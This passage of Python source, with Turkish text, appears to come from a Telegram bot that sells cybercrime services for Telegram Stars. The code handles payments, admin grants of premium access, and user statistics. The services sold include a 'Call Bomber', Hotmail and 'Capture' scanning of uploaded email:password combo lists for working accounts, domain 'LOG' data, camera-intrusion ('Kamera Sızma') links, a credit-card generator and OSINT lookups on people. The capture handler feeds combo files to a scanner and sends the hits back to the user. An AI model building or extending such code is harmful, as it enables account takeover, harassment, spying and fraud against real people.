                    conn = sqlite3.connect(DB_PATH)
                    c = conn.cursor()
                    c.execute(
                        "INSERT INTO tginfo_purchases (user_id,username,package,queries,stars,date) VALUES (?,?,?,?,?,?)",
                        (uid, username, f"{q} Hak", q, stars, datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
                    )
                    conn.commit(); conn.close()
                except Exception as e:
                    print("[tginfo pay]", e)
                bot_instance.reply_to(msg, f"✅ Telegram Info +{q} hak eklendi!\nBakiye: {tginfo_get_balance(uid)}")
                return

        if payload.startswith("callbomber_q_"):
            qty = payload.replace("callbomber_q_", "")
            pkg_map = {"1": CALLBOMBER_PKG_1, "3": CALLBOMBER_PKG_3, "4": CALLBOMBER_PKG_4, "5": CALLBOMBER_PKG_5}
            if qty in pkg_map:
                q, stars = pkg_map[qty]
                callbomber_add_balance(uid, q)
                conn = sqlite3.connect(DB_PATH)
                c = conn.cursor()
                c.execute(
                    "INSERT INTO callbomber_purchases (user_id,username,package,queries,stars,date) VALUES (?,?,?,?,?,?)",
                    (uid, username, f"{q} Hak", q, stars, datetime.now().strftime("%Y-%m-%d %H:%M:%S"))
                )
                conn.commit(); conn.close()
                bot_instance.reply_to(msg, f"✅ Call Bomber +{q} hak eklendi!\nBakiye: {callbomber_get_balance(uid)}")
                return
        if payload.startswith("callbomber_t_"):
            days = payload.replace("callbomber_t_", "")
            tmap = {"1": CALLBOMBER_TIME_1D, "7": CALLBOMBER_TIME_7D, "30": CALLBOMBER_TIME_30D}
            if days in tmap:
                d, stars = tmap[days]
                set_premium_callbomber(uid, username, days=int(d), stars=stars, package_label=f"Call Bomber {d}g")
                bot_instance.reply_to(msg, f"✅ Call Bomber {d} gun uyelik aktif!\n{callbomber_status_text(uid)}")
                return


        # Türkiye hak / süre paketleri
        if payload.startswith("turkey_q_"):
            qty_s = payload.replace("turkey_q_", "")
            pkg_map = {
                "20": TURKEY_PKG_20,
                "45": TURKEY_PKG_45,
                "65": TURKEY_PKG_65,
                "85": TURKEY_PKG_85,
                "100": TURKEY_PKG_100,
            }
            if qty_s in pkg_map:
                qty, stars = pkg_map[qty_s]
                turkey_add_balance(uid, qty)
                bal = turkey_get_balance(uid)
                bot_instance.reply_to(
                    msg,
                    "🎉 <b>Ödeme Başarılı!</b>\n"
                    f"🇹🇷 +{qty} sorgu hakkı\n"
                    f"💰 Bakiye: <b>{bal}</b>\n"
                    f"{turkey_status_text(uid)}",
                    parse_mode="HTML",
                )
                try:
                    bot_instance.send_message(
                        ADMIN_ID,
                        f"💰 TR SORGU SATIN ALMA\n👤 @{username}\n📦 {qty} hak — {stars}⭐",
                    )
                except Exception:
                    pass
            return
        if payload.startswith("turkey_t_"):
            days_s = payload.replace("turkey_t_", "")
            pkg_map = {
                "3": TURKEY_TIME_3D,
                "7": TURKEY_TIME_7D,
                "30": TURKEY_TIME_30D,
            }
            if days_s in pkg_map:
                days, stars = pkg_map[days_s]
                until = turkey_set_premium_days(uid, days)
                labels = {"3": "3 Günlük", "7": "Haftalık", "30": "Aylık"}
                bot_instance.reply_to(
                    msg,
                    "🎉 <b>Ödeme Başarılı!</b>\n"
                    f"⏱ {labels.get(days_s)} sınırsız Türkiye sorgu\n"
                    f"📅 Bitiş: <b>{until}</b>\n"
                    f"{turkey_status_text(uid)}",
                    parse_mode="HTML",
                )
                try:
                    bot_instance.send_message(
                        ADMIN_ID,
                        f"💰 TR SÜRE PAKETİ\n👤 @{username}\n📦 {labels.get(days_s)} — {stars}⭐",
                    )
                except Exception:
                    pass
            return

        if payload.startswith("mobius_"):
            pkg = payload.replace("mobius_", "")
            pkg_map = {
                "15": (MOBIUS_PACKAGE_15, MOBIUS_PRICE_15, "15 Telegram OSINT"),
                "75": (MOBIUS_PACKAGE_75, MOBIUS_PRICE_75, "75 Telegram OSINT"),
                "300": (MOBIUS_PACKAGE_300, MOBIUS_PRICE_300, "300 Telegram OSINT"),
                "1000": (MOBIUS_PACKAGE_1000, MOBIUS_PRICE_1000, "1000 Telegram OSINT"),
            }
            if pkg in pkg_map:
                qty, stars, label = pkg_map[pkg]
                mobius_add_balance(uid, qty)
                bot_instance.reply_to(
                    msg,
                    "🎉 <b>Ödeme Başarılı!</b>\n"
                    f"🔍 {label}\n"
                    f"➕ +{qty} hak\n"
                    f"💰 Bakiye: <b>{mobius_get_balance(uid)}</b>",
                    parse_mode="HTML",
                )
                try:
                    bot_instance.send_message(ADMIN_ID, f"💰 TG-OSINT SATIN ALMA\n👤 @{username}\n📦 {label} — {stars}⭐")
                except Exception:
                    pass
            return
        if payload.startswith("vesika_"):
            pkg = payload.replace("vesika_", "")
            pkg_map = {
                "5": (VESIKA_PACKAGE_5, VESIKA_PRICE_5, "5 Vesika"),
                "15": (VESIKA_PACKAGE_15, VESIKA_PRICE_15, "15 Vesika"),
                "30": (VESIKA_PACKAGE_30, VESIKA_PRICE_30, "30 Vesika"),
            }
            if pkg in pkg_map:
                qty, stars, label = pkg_map[pkg]
                vesika_add_balance(uid, qty)
                bot_instance.reply_to(
                    msg,
                    "🎉 <b>Ödeme Başarılı!</b>\n"
                    f"🪪 {label}\n"
                    f"➕ +{qty} vesika hakkı\n"
                    f"💰 Bakiye: <b>{vesika_get_balance(uid)}</b>",
                    parse_mode="HTML",
                )
                try:
                    bot_instance.send_message(ADMIN_ID, f"💰 VESİKA SATIN ALMA\n👤 @{username}\n📦 {label} — {stars}⭐")
                except Exception:
                    pass
            return
        if payload.startswith("combo_"):
            pkg = payload.replace("combo_", "")
            pkg_map = {
                "10": (COMBO_PACKAGE_10, COMBO_PRICE_10, "10 Sorgu"),
                "25": (COMBO_PACKAGE_25, COMBO_PRICE_25, "25 Sorgu"),
                "50": (COMBO_PACKAGE_50, COMBO_PRICE_50, "50 Sorgu"),
                "100": (COMBO_PACKAGE_100, COMBO_PRICE_100, "100 Sorgu"),
            }
            if pkg in pkg_map:
                qty, stars, label = pkg_map[pkg]
                combo_add_balance(uid, qty)
                combo_log_purchase(uid, username, label, qty, stars)
                bot_instance.reply_to(
                    msg,
                    "🎉 <b>Ödeme Başarılı!</b>\n"
                    f"📦 {label}\n"
                    f"➕ +{qty} Combo hakkı\n"
                    f"💰 Bakiye: <b>{combo_get_balance(uid)}</b>",
                    parse_mode="HTML",
                )
                try:
                    bot_instance.send_message(ADMIN_ID, f"💰 COMBO SATIN ALMA\n👤 @{username}\n📦 {label} — {stars}⭐")
                except Exception:
                    pass
            return
        
        if payload.startswith("accid_"):
            # Birlesik servis: Account ID satinalmalari Telegram ID bakiyesine yazilir
            pkg = payload.replace("accid_", "")
            pkg_map = {"25":(TGID_PACKAGE_25,TGID_PRICE_25,"25 Sorgu"),"45":(TGID_PACKAGE_50,TGID_PRICE_50,"50 Sorgu"),"95":(TGID_PACKAGE_100,TGID_PRICE_100,"100 Sorgu"),
                       "50":(TGID_PACKAGE_50,TGID_PRICE_50,"50 Sorgu"),"100":(TGID_PACKAGE_100,TGID_PRICE_100,"100 Sorgu")}
            if pkg in pkg_map:
                qty, stars, label = pkg_map[pkg]
                tgid_add_balance(uid, qty)
                tgid_log_purchase(uid, username, label, qty, stars)
                bot_instance.reply_to(msg,
                    f"🎉 <b>Ödeme Başarılı!</b>\n💎 {label}\n➕ +{qty} Telegram ID sorgu hakkı\n💰 Bakiye: <b>{tgid_get_balance(uid)}</b>", parse_mode="HTML")
                try: bot_instance.send_message(ADMIN_ID, f"💰 TG-ID SATIN ALMA (accid payload)\n👤 @{username}\n📦 {label} — {stars}⭐")
                except: pass
            return
        if payload.startswith("aiimg_"):
            pkg_num = payload.replace("aiimg_", "")
            pkg_map = {
                "10": (AIIMG_PACKAGE_10, AIIMG_PRICE_10, "10 Hak"),
                "20": (AIIMG_PACKAGE_20, AIIMG_PRICE_20, "20 Hak"),
                "30": (AIIMG_PACKAGE_30, AIIMG_PRICE_30, "30 Hak"),
                "50": (AIIMG_PACKAGE_50, AIIMG_PRICE_50, "50 Hak"),
                "100": (AIIMG_PACKAGE_100, AIIMG_PRICE_100, "100 Hak"),
            }
            if pkg_num in pkg_map:
                qty, stars, label = pkg_map[pkg_num]
                aiimg_add_balance(uid, qty)
                aiimg_log_purchase(uid, username, label, qty, stars)
                bot_instance.reply_to(msg,
                    f"🎉 <b>Ödeme Başarılı!</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                    f"🎨 Paket: <b>{label}</b>\n➕ Eklenen: <b>+{qty}</b> AI Image hakkı\n"
                    f"💰 Yeni Bakiye: <b>{aiimg_get_balance(uid)}</b>\n\n"
                    f"Hemen resim üretmeye başlayabilirsin! 🎨", parse_mode="HTML")
                try:
                    bot_instance.send_message(ADMIN_ID,
                        f"💰 <b>YENİ AI IMAGE SATIN ALMA!</b>\n👤 @{username}\n📦 {label} — {stars} ⭐")
                except: pass
            return
        if payload == "premium":
            set_premium(uid, username)
            bot_instance.reply_to(msg, "🎉 **Hotmail Premium aktif!**\n📧 Sınırsız Hotmail + 📸 Sınırsız Capture + 🔖 Sınırsız Keyword + 🆔 Sınırsız TG-ID erişimi kazandın.")
            bot_instance.send_message(ADMIN_ID, f"📧 <b>YENİ HOTMAIL PREMIUM</b>\n👤 @{username}\n🆔 {uid}\n💰 {PREMIUM_PRICE} Stars")
        elif payload in ("lmnx", "sx_day", "sx_week", "sx_month"):
            pkg_map = {
                "sx_day":   (1, SEARCHX_PRICE_DAY, "1 Günlük"),
                "sx_week":  (7, SEARCHX_PRICE_WEEK, "1 Haftalık"),
                "sx_month": (30, SEARCHX_PRICE_MONTH, "1 Aylık"),
                "lmnx":     (30, SEARCHX_PRICE_MONTH, "1 Aylık"),
            }
            days, stars, label = pkg_map.get(payload, (30, SEARCHX_PRICE_MONTH, "1 Aylık"))
            set_premium_lmnx(uid, username, days=days, stars=stars, package_label=f"SearchX {label}")
            left = searchx_premium_left(uid)
            bot_instance.reply_to(
                msg,
                f"🎉 <b>SearchX 😈 Premium aktif!</b>\n"
                f"📦 Paket: <b>{label}</b>\n"
                f"⏱ Kalan: <b>{left}</b>\n"
                f"💰 {stars}⭐\n\n"
                f"🌐 Network · 🔐 Crypto · 📱 Intel\n"
                f"💳 CC Generator · 📧 Ghost Mail",
                parse_mode="HTML"
            )
            try:
                bot_instance.send_message(
                    ADMIN_ID,
                    f"😈 <b>YENİ SearchX PREMIUM</b>\n👤 @{username}\n🆔 {uid}\n📦 {label} — {stars}⭐"
                )
            except Exception:
                pass
        elif payload == "osint":

            set_premium_osint(uid, username)
            bot_instance.reply_to(msg, "🌍 **OSINT Premium aktif!**\n🔍 LeakSights OSINT (30+ Sorgu) erişimi kazandın.")
            bot_instance.send_message(ADMIN_ID, f"🌍 <b>YENİ OSINT PREMIUM</b>\n👤 @{username}\n🆔 {uid}\n💰 {OSINT_PRICE} Stars")
        elif payload == "log":
            set_premium_log(uid, username)
            bot_instance.reply_to(
                msg,
                "🎉 <b>LOG Premium aktif!</b>\n"
                "📂 Sınırsız domain log çekme erişimi kazandın.\n"
                "📅 Veriler: <b>2025 & 2026</b>",
                parse_mode="HTML"
            )
            bot_instance.send_message(ADMIN_ID, f"📂 <b>YENİ LOG PREMIUM</b>\n👤 @{username}\n🆔 {uid}\n💰 {LOG_PRICE} Stars")
        elif payload == "camera":
            set_premium_camera(uid, username)
            bot_instance.reply_to(
                msg,
                "🎉 <b>Kamera Sızma Üyeliği aktif!</b>\n"
                "📷 Artık sınırsız kamera linki oluşturabilirsin.\n"
                "Araçlar → Kamera Sızma 📷 ile devam et.",
                parse_mode="HTML"
            )
            try:
                bot_instance.send_message(
                    ADMIN_ID,
                    f"📷 <b>YENİ KAMERA ÜYELİK</b>\n👤 @{username}\n🆔 {uid}\n💰 {CAMERA_PRICE}⭐"
                )
            except Exception:
                pass

# ══════════════════════════════════════════════════════════════
#  PROCESS FUNCTIONS
# ══════════════════════════════════════════════════════════════
def _resolve_target(text):
    """@kullanici veya sayısal ID → (user_id, username). ID her zaman kabul edilir."""
    if not text:
        return (None, None)
    text = text.strip()
    if text.startswith("@"):
        username = text[1:].strip()
        if not username:
            return (None, None)
        row = find_user_by_username(username)
        if row:
            return (row[0], row[1] or username)
        # DB'de yok — username ile bulunamadı
        return (None, None)
    # Sadece rakam
    digits = "".join(ch for ch in text if ch.isdigit())
    if digits and len(digits) >= 5:
        user_id = int(digits)
        add_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT user_id, username FROM users WHERE user_id=?", (user_id,))
        row = c.fetchone()
        conn.close()
        if row:
            return (row[0], row[1] or str(row[0]))
        return (user_id, str(user_id))
    return (None, None)

def _admin_premium_select_user(msg, bot_instance):
    if msg.from_user.id != ADMIN_ID:
        return
    tid, tuname = _resolve_target(msg.text.strip() if msg.text else "")
    if not tid:
        bot_instance.reply_to(
            msg,
            "❌ Kullanıcı bulunamadı!\n"
            "• Sayısal <b>Telegram ID</b> gir (önerilen)\n"
            "• veya botu daha önce kullanmış @kullaniciadi\n"
            "Örnek: <code>123456789</code>",
            parse_mode="HTML"
        )
        return
    add_user(tid, tuname or "", "Premium Verildi")
    # Callback'te username underscore sorunu olmasın diye sadece ID
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(
        _btn("Hotmail Premium Ver", f"adm_give_hotmail_{tid}", icon="premium"),
        _btn("OSINT Premium Ver", f"adm_give_osint_{tid}", icon="premium"),
        _btn("Capture Premium Ver", f"adm_give_capture_{tid}", icon="premium"),
        _btn("LOG Premium Ver", f"adm_give_log_{tid}", icon="premium"),
    )
    bot_instance.send_message(
        msg.chat.id,
        f"👤 Kullanıcı: <b>@{tuname or tid}</b>\n🆔 ID: <code>{tid}</code>\n\nHangi premiumu vermek istiyorsun?",
        reply_markup=mk,
        parse_mode="HTML"
    )

def _admin_give_premium_hotmail(call, tid, tuname, bot_instance):
    try:
        bot_instance.answer_callback_query(call.id)
    except Exception:
        pass
    add_user(tid, tuname or "", "")
    if is_premium(tid):
        try:
            bot_instance.edit_message_text(
                f"ℹ️ <code>{tid}</code> zaten Hotmail Premium!",
                call.message.chat.id, call.message.message_id, parse_mode="HTML"
            )
        except Exception:
            pass
        return
    if set_premium(tid, tuname or str(tid)):
        ok = is_premium(tid)
        try:
            bot_instance.edit_message_text(
                f"{'✅' if ok else '⚠️'} Hotmail Premium {'verildi' if ok else 'yazıldı ama doğrulanamadı'}!\n"
                f"👤 <code>{tid}</code> @{tuname or '—'}",
                call.message.chat.id, call.message.message_id, parse_mode="HTML"
            )
        except Exception:
            pass
        try:
            bot_instance.send_message(
                tid,
                "🎁 <b>Admin sana Hotmail Premium verdi!</b>\n"
                "📧 Sınırsız Hotmail · 📸 Capture · 🔖 Keyword · 🆔 TG-ID",
                parse_mode="HTML"
            )
        except Exception:
            pass
    else:
        try:
            bot_instance.edit_message_text("❌ Premium verilemedi (DB hatası).", call.message.chat.id, call.message.message_id)
        except Exception:
            pass

def _admin_give_premium_osint(call, tid, tuname, bot_instance):
    try:
        bot_instance.answer_callback_query(call.id)
    except Exception:
        pass
    add_user(tid, tuname or "", "")
    if is_premium_osint(tid):
        try:
            bot_instance.edit_message_text(
                f"ℹ️ <code>{tid}</code> zaten OSINT Premium!",
                call.message.chat.id, call.message.message_id, parse_mode="HTML"
            )
        except Exception:
            pass
        return
    if set_premium_osint(tid, tuname or str(tid)):
        try:
            bot_instance.edit_message_text(
                f"✅ OSINT Premium verildi!\n👤 <code>{tid}</code>",
                call.message.chat.id, call.message.message_id, parse_mode="HTML"
            )
        except Exception:
            pass
        try:
            bot_instance.send_message(tid, "🎁 <b>Admin sana OSINT Premium verdi!</b>\n🌍 LeakSights 30+ sorgu aktif.", parse_mode="HTML")
        except Exception:
            pass
    else:
        try:
            bot_instance.edit_message_text("❌ OSINT Premium verilemedi.", call.message.chat.id, call.message.message_id)
        except Exception:
            pass

def _admin_give_premium_capture(call, tid, tuname, bot_instance):
    # Capture Hotmail premium ile aynı flag
    _admin_give_premium_hotmail(call, tid, tuname, bot_instance)

def _admin_give_premium_log(call, tid, tuname, bot_instance):
    try:
        bot_instance.answer_callback_query(call.id)
    except Exception:
        pass
    add_user(tid, tuname or "", "")
    if is_premium_log(tid):
        try:
            bot_instance.edit_message_text(
                f"ℹ️ <code>{tid}</code> zaten LOG Premium!",
                call.message.chat.id, call.message.message_id, parse_mode="HTML"
            )
        except Exception:
            pass
        return
    if set_premium_log(tid, tuname or str(tid)):
        try:
            bot_instance.edit_message_text(
                f"✅ LOG Premium verildi!\n👤 <code>{tid}</code>",
                call.message.chat.id, call.message.message_id, parse_mode="HTML"
            )
        except Exception:
            pass
        try:
            bot_instance.send_message(
                tid,
                "🎁 <b>Admin sana LOG Premium verdi!</b>\n📂 Sınırsız domain log çekme aktif.\n📅 Veriler: 2025 & 2026",
                parse_mode="HTML"
            )
        except Exception:
            pass
    else:
        try:
            bot_instance.edit_message_text("❌ LOG Premium verilemedi.", call.message.chat.id, call.message.message_id)
        except Exception:
            pass

def _process_add_keyword(msg, bot_instance, uid):
    text = msg.text.strip()
    if not text:
        bot_instance.reply_to(msg, "❌ Geçersiz keyword!"); return
    new_keywords = [k.strip().lower() for k in text.split(',') if k.strip()]
    if not new_keywords:
        bot_instance.reply_to(msg, "❌ Geçersiz keyword!"); return
    current_keywords = get_user_keywords(uid); added = []; failed = []
    for kw in new_keywords:
        if kw in current_keywords: failed.append(f"'{kw}' zaten mevcut"); continue
        if not can_add_keyword(uid): failed.append(f"Limit dolu! ({get_keyword_limit_text(uid)})"); break
        current_keywords.append(kw); added.append(kw)
    if added:
        set_user_keywords(uid, current_keywords)
        bot_instance.reply_to(msg, f"✅ **Keywordler eklendi!**\n➕ Eklenen: {', '.join(added)}\n📊 Mevcut: {', '.join(current_keywords)}\n📌 Limit: {get_keyword_limit_text(uid)}")
    else:
        bot_instance.reply_to(msg, f"❌ **Keyword eklenemedi!**\n{', '.join(failed)}\n📊 Mevcut: {', '.join(current_keywords)}")

def _process_del_keyword(msg, bot_instance, uid):
    text = msg.text.strip().lower()
    if not text:
        bot_instance.reply_to(msg, "❌ Geçersiz keyword!"); return
    del_keywords = [k.strip() for k in text.split(',') if k.strip()]
    current_keywords = get_user_keywords(uid); removed = []; not_found = []
    for kw in del_keywords:
        if kw in current_keywords: current_keywords.remove(kw); removed.append(kw)
        else: not_found.append(kw)
    if removed:
        set_user_keywords(uid, current_keywords)
        result_msg = f"✅ **Keywordler silindi!**\n🗑️ Silinen: {', '.join(removed)}\n"
        if not_found: result_msg += f"❌ Bulunamadı: {', '.join(not_found)}\n"
        result_msg += f"\n📊 Mevcut: {', '.join(current_keywords)}"
        bot_instance.reply_to(msg, result_msg)
    else:
        bot_instance.reply_to(msg, f"❌ **Hiçbir keyword silinemedi!**\n❌ Bulunamadı: {', '.join(not_found)}")

def _process_capture_file(msg, bot_instance, target_app):
    uid = msg.from_user.id
    if not msg.document:
        bot_instance.reply_to(msg, "❌ Lütfen geçerli bir dosya gönderin!"); return
    try:
        file_info = bot_instance.get_file(msg.document.file_id)
        downloaded = bot_instance.download_file(file_info.file_path)
        combo_text = downloaded.decode("utf-8", errors="ignore")
        combo_list = [l.strip() for l in combo_text.splitlines() if l.strip() and ":" in l.strip()]
        if not combo_list:
            bot_instance.reply_to(msg, "❌ Dosyada geçerli combo bulunamadı!"); return
        if not can_use_capture(uid):
            bot_instance.reply_to(msg, f"❌ **Capture hakkınız doldu!**\n📊 Kullanım: {get_capture_used(uid)}/{FREE_CAPTURE_LIMIT}")
            return
        platform_name = "Tüm Platformlar"
        if target_app:
            for num, app_mail in CAPTURE_APPS.items():
                if app_mail == target_app: platform_name = CAPTURE_NAMES[num]; break
        increment_capture_used(uid)
        status_msg = bot_instance.reply_to(msg,
            f"📸 **Capture Taraması Başladı!**\n📂 Toplam: {len(combo_list)} satır\n"
            f"🎯 Hedef: {platform_name}\n⏳ Lütfen bekleyin...")
        def run_capture():
            user_name = get_user_name(uid); is_prem = is_premium(uid)
            start_capture_scan(combo_list, uid, user_name, is_prem, target_app)
            with CAPTURE_LOCK:
                results = CAPTURE_RESULTS.get(uid, []); bad_count = CAPTURE_BAD; processed = CAPTURE_PROCESSED
                if results:
                    try:
                        bot_instance.edit_message_text(
                            f"✅ **Capture Tamamlandı!**\n📊 Toplam Hit: {len(results)}\n❌ Bad: {bad_count}\n📂 İşlenen: {processed}",
                            uid, status_msg.message_id)
                        if os.path.exists(f"capture_hits_{uid}.txt") and os.path.getsize(f"capture_hits_{uid}.txt") > 0:
                            with open(f"capture_hits_{uid}.txt", "rb") as f:
                                bot_instance.send_document(uid, f, caption=f"📸 {len(results)}x Capture Hit")
                            os.remove(f"capture_hits_{uid}.txt")
                    except: pass
                else:
                    try: bot_instance.edit_message_text(f"❌ **Hit bulunamadı!**\n📂 İşlenen: {processed}\n❌ Bad: {bad_count}", uid, status_msg.message_id)
                    except: pass
        threading.Thread(target=run_capture, daemon=True).start()
    except Exception as e:
        bot_instance.reply_to(msg, f"❌ Dosya okunamadı: {e}")

def _show_stats(chat_id, uid, bot_instance):
    row = get_user_stats(uid)
    if not row:
        bot_instance.send_message(chat_id, s(uid, "no_stats")); return
    checks, combos, jdate, is_prem, is_prem_osint, prem_date, prem_osint_date, uname, fname, keywords, is_banned_user, ban_reason, capture_used = row
    daily = get_daily_usage(uid)
    limit = PREMIUM_CHECK_LIMIT if is_prem else FREE_CHECK_LIMIT
    tr_status = turkey_status_text(uid) if "turkey_status_text" in globals() else "—"
    log_status = get_log_limit_text(uid) if "get_log_limit_text" in globals() else "—"
    sx = "⭐ AKTİF" if is_premium_lmnx(uid) else "❌ Pasif"
    now = datetime.now().strftime("%d.%m.%Y %H:%M")
    txt = (
        f"📊 <b>İSTATİSTİKLERİN</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ Canlı: <b>{now}</b>\n\n"
        f"📦 <b>KULLANIM</b>\n"
        f"┣ 🔍 Check: <b>{checks}</b>\n"
        f"┣ 📦 Combo: <b>{combos}</b>\n"
        f"┣ 📅 Günlük: <b>{daily['checks']}/{limit}</b>\n"
        f"┗ 📸 Capture: <b>{capture_used}</b>/{'♾️' if is_prem else FREE_CAPTURE_LIMIT}\n\n"
        f"🇹🇷 <b>TÜRKİYE</b>\n"
        f"┗ {tr_status}\n\n"
        f"📂 <b>LOG</b>: {log_status}\n\n"
        f"⭐ <b>PREMIUM</b>\n"
        f"┣ 📧 Hotmail: {'⭐ AKTİF' if is_prem else '❌ Pasif'}\n"
        f"┣ 😈 SearchX: {sx}\n"
        f"┗ 🌍 OSINT: {'⭐ AKTİF' if is_prem_osint else '❌ Pasif'}\n\n"
        f"👨‍💻 @dijitaliz"
    )
    bot_instance.send_message(chat_id, txt, parse_mode="HTML")

def _show_profile(chat_id, uid, bot_instance):
    row = get_user_stats(uid)
    if not row:
        bot_instance.send_message(chat_id, s(uid, "no_stats")); return
    checks, combos, jdate, is_prem, is_prem_osint, prem_date, prem_osint_date, uname, fname, keywords, is_banned_user, ban_reason, capture_used = row
    user_name = get_user_name(uid)
    daily = get_daily_usage(uid)
    limit = PREMIUM_CHECK_LIMIT if is_prem else FREE_CHECK_LIMIT
    kw_list = keywords.split(',') if keywords else []
    now = datetime.now().strftime("%d.%m.%Y %H:%M")
    tr_st = turkey_status_text(uid) if "turkey_status_text" in dir() or True else "—"
    try:
        tr_st = turkey_status_text(uid)
    except Exception:
        tr_st = "—"
    try:
        log_st = get_log_limit_text(uid)
    except Exception:
        log_st = "—"
    try:
        sx_on = is_premium_lmnx(uid)
    except Exception:
        sx_on = False
    try:
        cam_on = is_premium_camera(uid)
    except Exception:
        cam_on = False
    durum = "🔴 YASAKLI" if is_banned_user else "🟢 AKTİF"
    lisans = "⭐ PREMIUM" if is_prem else "🆓 FREE"
    txt = (
        f"👤 <b>PROFİL</b>\n"
        f"━━━━ 🕵🏻 Cyber Search ━━━━\n"
        f"⏱ <b>{now}</b>\n\n"
        f"🪪 <b>KİMLİK</b>\n"
        f"┣ İsim: <b>{html.escape(str(user_name))}</b>\n"
        f"┣ ID: <code>{uid}</code>\n"
        f"┣ Kullanıcı: @{html.escape(str(uname or '—'))}\n"
        f"┣ Durum: {durum}\n"
        f"┣ Lisans: {lisans}\n"
        f"┗ Kayıt: <b>{jdate or '—'}</b>\n\n"
        f"📊 <b>ÖZET</b>\n"
        f"┣ 🔍 Check: <b>{checks}</b> · 📦 Combo: <b>{combos}</b>\n"
        f"┣ 📅 Günlük: <b>{daily['checks']}/{limit}</b>\n"
        f"┣ 🎯 Hit: <b>{daily['hits']}</b>\n"
        f"┣ 🔖 Keyword: <b>{len(kw_list)}</b> ({get_keyword_limit_text(uid)})\n"
        f"┗ 📸 Capture: <b>{capture_used}</b>/{'♾️' if is_prem else FREE_CAPTURE_LIMIT}\n\n"
        f"🇹🇷 <b>TÜRKİYE</b>: {tr_st}\n"
        f"📂 <b>LOG</b>: {log_st}\n\n"
        f"⭐ <b>ÜYELİKLER</b>\n"
        f"┣ 📧 Hotmail: {'⭐ AKTİF' if is_prem else '❌'}\n"
        f"┣ 😈 SearchX: {'⭐ AKTİF' if sx_on else '❌'}\n"
        f"┣ 🌍 OSINT: {'⭐ AKTİF' if is_prem_osint else '❌'}\n"
        f"┗ 📷 Kamera: {'⭐ AKTİF' if cam_on else '❌'}\n\n"
        f"👨‍💻 @dijitaliz"
    )
    bot_instance.send_message(chat_id, txt, parse_mode="HTML")

def _show_leaderboard(chat_id, uid, bot_instance):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute(
        "SELECT user_id,username,first_name,total_checks,total_combos,is_premium,is_premium_osint "
        "FROM users WHERE is_banned=0 ORDER BY total_combos DESC, total_checks DESC LIMIT 10"
    )
    users = c.fetchall()
    try:
        c.execute("SELECT COUNT(*) FROM users WHERE is_banned=0")
        total_users = c.fetchone()[0] or 0
        c.execute("SELECT COALESCE(SUM(total_combos),0), COALESCE(SUM(total_checks),0) FROM users WHERE is_banned=0")
        sum_combo, sum_check = c.fetchone()
    except Exception:
        total_users, sum_combo, sum_check = 0, 0, 0
    conn.close()
    now = datetime.now().strftime("%d.%m.%Y %H:%M:%S")
    if not users:
        bot_instance.send_message(
            chat_id,
            f"🏆 <b>LİDER TABLOSU</b>\n━━━━━━━━━━━━━━━━━━━━\n"
            f"⏱ {now}\n❌ Henüz veri yok.\n\n👨‍💻 @dijitaliz",
            parse_mode="HTML",
        )
        return
    medals = ["🥇", "🥈", "🥉", "4️⃣", "5️⃣", "6️⃣", "7️⃣", "8️⃣", "9️⃣", "🔟"]
    lines = [
        "🏆 <b>LİDER TABLOSU</b>",
        "━━━━ 🕵🏻 Cyber Search ━━━━",
        f"⏱ Canlı: <b>{now}</b>",
        f"👥 Aktif üye: <b>{total_users}</b>",
        f"📦 Toplam combo: <b>{sum_combo}</b> · 🔍 Check: <b>{sum_check}</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        "",
    ]
    for i, (u_id, uname, fname, tchk, tcmb, is_prem, is_prem_osint) in enumerate(users):
        nm = html.escape((fname or uname or str(u_id))[:18])
        badge = "⭐" if (is_prem or is_prem_osint) else "·"
        me = " ◀️" if u_id == uid else ""
        lines.append(f"{medals[i]} <b>{nm}</b> {badge}{me}")
        lines.append(f"    📦 <b>{tcmb}</b> combo  ·  🔍 <b>{tchk}</b> check")
    lines.append("")
    lines.append("━━━━━━━━━━━━━━━━━━━━")
    lines.append("👨‍💻 @dijitaliz")
    bot_instance.send_message(chat_id, "\n".join(lines), parse_mode="HTML")

def _show_api_menu(chat_id, uid, bot_instance, edit=None):
    cur = api_pref(uid)
    if cur is None or cur < 0:
        cur_name = "Tüm API'ler (birleşik)"
        cur = -1
    elif 0 <= cur < len(API_LIST):
        cur_name = API_LIST[cur]["name"]
    else:
        cur_name = "Tüm API'ler (birleşik)"
        cur = -1
    txt = (
        "⚙️ <b>COMBO API SEÇİMİ</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        + f"📌 Aktif: <b>{cur_name}</b>\n\n"
        + "Combo çekerken hangi kaynaktan aransın?\n"
        + "• Tek API → sadece o kaynak\n"
        + "• Tüm API'ler → hepsini birleştirir"
    )
    mk = InlineKeyboardMarkup(row_width=1)
    ico_all = "✅" if cur < 0 else "◻️"
    mk.add(_btn(f"{ico_all} Tüm API'ler (birleşik)", "setapi_default", "success" if cur < 0 else "primary", icon="settings"))
    for i, api in enumerate(API_LIST):
        ico = "✅" if i == cur else "◻️"
        style = "success" if i == cur else "primary"
        mk.add(_btn(f"{ico} {api['name']}", f"setapi_{i}", style, icon="settings"))
    mk.add(_btn("Combo Çek", "combo_start_from_api", "success", icon="combo"))
    mk.add(_btn("Ana Menu", "goto_home", "danger", icon="home"))
    if edit:
        try:
            bot_instance.edit_message_text(txt, edit[0], edit[1], reply_markup=mk, parse_mode="HTML")
            return
        except Exception:
            pass
    bot_instance.send_message(chat_id, txt, reply_markup=mk, parse_mode="HTML")


def _show_help(chat_id, uid, bot_instance):
    status = "⭐ PREMIUM" if is_premium(uid) else "🆓 Ücretsiz"
    txt = s(uid, "help_content", status=status)
    bot_instance.send_message(chat_id, txt)



def combo_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO combo_users (user_id) VALUES (?)", (user_id,))
        conn.commit(); conn.close()
    except Exception:
        pass

def combo_get(user_id, col):
    try:
        combo_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"SELECT {col} FROM combo_users WHERE user_id=?", (user_id,))
        r = c.fetchone(); conn.close()
        return r[0] if r else 0
    except Exception:
        return 0

def combo_set(user_id, col, val):
    try:
        combo_init_user(user_id)
